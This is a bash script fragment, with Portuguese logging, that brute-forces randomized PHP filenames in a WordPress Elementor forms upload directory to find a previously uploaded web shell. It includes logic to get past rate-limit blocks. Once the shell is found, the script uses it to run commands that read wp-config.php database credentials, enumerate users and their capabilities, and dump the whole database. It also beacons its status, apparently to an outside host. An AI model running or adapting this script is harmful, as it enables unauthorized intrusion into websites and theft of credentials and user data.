for E in $EPOCHS; do
  tel=$(( $(date +%s) - t0 ))
  (( tel > TBUDGET )) && { log "orcamento global estourado ($tel s) - para antes de $E"; break; }
  case "$DECKV" in
    phpsp) DECKFMT="%s%s%05x.php%%20/\n" ;;  # "X.php /" (espaco + barra)
    phpsn) DECKFMT="%s%s%05x.php%%20\n" ;;  # "X.php " (espaco, SEM barra)
    *)     DECKFMT="%s%s%05x.php/\n" ;;     # "X.php/" (liso + barra)
  esac
  awk -v p="$E" -v f="$FORMS" -v fmt="$DECKFMT" 'BEGIN{for(i=0;i<1000000;i++) printf fmt, f, p, i}' > "/tmp/u_$E.txt"
  shuf "/tmp/u_$E.txt" -o "/tmp/u_${E}_sh.txt"
  lo=0; nb=0; degen=0; wall=0; edrawn=0; c200=0; c404=0; r403=0; r000=0; wbfail=0
  et0=$(date +%s)
  while (( lo < 1000000 )); do
    (( $(date +%s) - et0 > BUDGET )) && { log "budget do epoch $E estourado (edrawn=$edrawn)"; break; }
    if (( wall )); then
      wbfail=$((wbfail + 1))
      if (( wbfail > WALLMAX )); then
        log "wall persistente no epoch $E (edrawn=$edrawn) - socorreu 1x e nao limou - PULA pro proximo epoch"
        break
      fi
      sleep 120
      read -r pi pd < <(calibpair)
      if [[ "$pi" == "200" && "$pd" == "404" ]]; then wall=0; degen=0; wbfail=0; log "WALL LIFTED no epoch $E"; continue; fi
      log "wall probe epoch $E: $pi $pd"
      if wallbreak; then wall=0; degen=0; wbfail=0; log "WALLBREAK OK epoch $E"; else continue; fi
      continue
    fi
    hi=$((lo+16)); (( hi > 1000000 )) && hi=1000000
    sed -n "$((lo+1)),$((hi))p" "/tmp/u_${E}_sh.txt" | awk '{printf "url = \"%s\"\n", $0}' > "$OUT/k.cfg"
    res=$(curl -s -Z --parallel-max 16 -K "$OUT/k.cfg" --head --max-time 20 --connect-timeout 8 \
          --retry 1 --retry-delay 0.3 --retry-all-errors -A "$UA" "${HDR[@]}" -o /dev/null \
          -w '%{http_code} %{url_effective}\n' 2>/dev/null)
    while IFS= read -r ln; do
      [[ "$ln" =~ ^[0-9]{3}\  ]] || continue
      edrawn=$((edrawn+1)); code="${ln%% *}"
      case "$code" in
        200) c200=$((c200+1));
          if [[ -z "$hitUrl" ]]; then
            u="${ln#* }"
            b2=$(curl -s --max-time 20 -A "$UA" "$u" | head -c 2000)
            if [[ "$b2" == *"RVG-"* ]]; then hitUrl="$u"; log "HIT NO EPOCH $E: $u (cobre RVG-POC/RVG-POC2/RVG-PHONE)"; fi
          fi;;
        404) c404=$((c404+1));;
        403) r403=$((r403+1));;
        000) r000=$((r000+1));;
      esac
    done <<< "$res"
    lo=$hi; nb=$((nb+1))
    if (( c200 + c404 > 0 )); then degen=0; else
      degen=$((degen+1))
      (( degen >= 3 )) && { wall=1; degen=0; log "WALL no epoch $E (b=$nb edrawn=$edrawn)"; }
    fi
    sleep 0.15
  done
  log "EPOCH $E FECHADO: drawn=$edrawn 200=$c200 404=$c404 403=$r403 000=$r000 batches=$nb"
  [[ -n "$hitUrl" ]] && break
done

if [[ -n "$hitUrl" ]]; then
  log "=== HIT CONFIRMADO: $hitUrl ==="
  beacon "canary-HIT url=$hitUrl"
  curl -s -G --max-time 60 -A "$UA" "$hitUrl" --data-urlencode 'c=W=$(find ~ /home /var/www /srv /www /app -maxdepth 6 -name wp-config.php 2>/dev/null | head -1); echo WPCONFIG=$W; FD=$(dirname "$W")/wp-content/uploads/elementor/forms; echo FORMS=$FD; ls -la "$FD" 2>/dev/null | head -400; echo NFILES=$(ls "$FD" 2>/dev/null | wc -l)' -o "$OUT/censo.txt"
  log "censo: $(head -c 400 "$OUT/censo.txt" | tr '\n' ' ')"
  cat > "$OUT/dumpcmd.txt" <<'DUMPEOF'
W=$(find ~ /home /var/www /srv /www /app -maxdepth 6 -name wp-config.php 2>/dev/null | head -1); echo "WPCONFIG=$W"; H=$(grep DB_HOST $W|cut -d"'" -f4); U=$(grep DB_USER $W|cut -d"'" -f4); P=$(grep DB_PASSWORD $W|cut -d"'" -f4); D=$(grep DB_NAME $W|cut -d"'" -f4); T=$(grep table_prefix $W|sed "s/.*'\([^']*\)'.*/\1/"); echo "HOST=$H USER=$U DB=$D PREFIX=$T"; echo "== TABLES =="; mysql -h"$H" -u"$U" -p"$P" "$D" -e "SHOW TABLES;"; echo "== COUNTS =="; for t in $(mysql -h"$H" -u"$U" -p"$P" -N "$D" -e "SHOW TABLES;"); do printf "%s\t" "$t"; mysql -h"$H" -u"$U" -p"$P" -N "$D" -e "SELECT COUNT(*) FROM \`$t\`;"; done; echo "== USERS+CAPS =="; mysql -h"$H" -u"$U" -p"$P" "$D" -e "SELECT ID,user_login,user_email,user_registered FROM ${T}users; SELECT um.user_id,u.user_login,um.meta_value FROM ${T}usermeta um JOIN ${T}users u ON u.ID=um.user_id WHERE um.meta_key LIKE '%capabilities%';"; echo "== DUMP =="; mysqldump -h"$H" -u"$U" -p"$P" --single-transaction --quick --skip-comments --skip-add-locks "$D"; echo "== END =="
DUMPEOF
  curl -s -G --max-time 300 -A "$UA" "$hitUrl" --data-urlencode "c@$OUT/dumpcmd.txt" -o "$OUT/rvg_dump_raw.txt"
  log "dump ?c=: $(wc -c < "$OUT/rvg_dump_raw.txt") B"
  if ! grep -q "== DUMP ==" "$OUT/rvg_dump_raw.txt"; then
    log "fallback ?d=1 (mysqli)"
    curl -s -G --max-time 300 -A "$UA" "$hitUrl" --data-urlencode "d=1" -o "$OUT/rvg_dump_raw.txt"
    log "dump mysqli: $(wc -c < "$OUT/rvg_dump_raw.txt") B"
  fi
  beacon "canary-done url=$hitUrl"
  log "===== CANARY FECHADO (HIT) ====="
else
  log "CANARY ALLMISS - epochs varridos: $(tr '\n' ' ' <<< "$EPOCHS")"
  beacon "canary-allmiss"
  log "===== CANARY FECHADO (ALLMISS) ====="
fi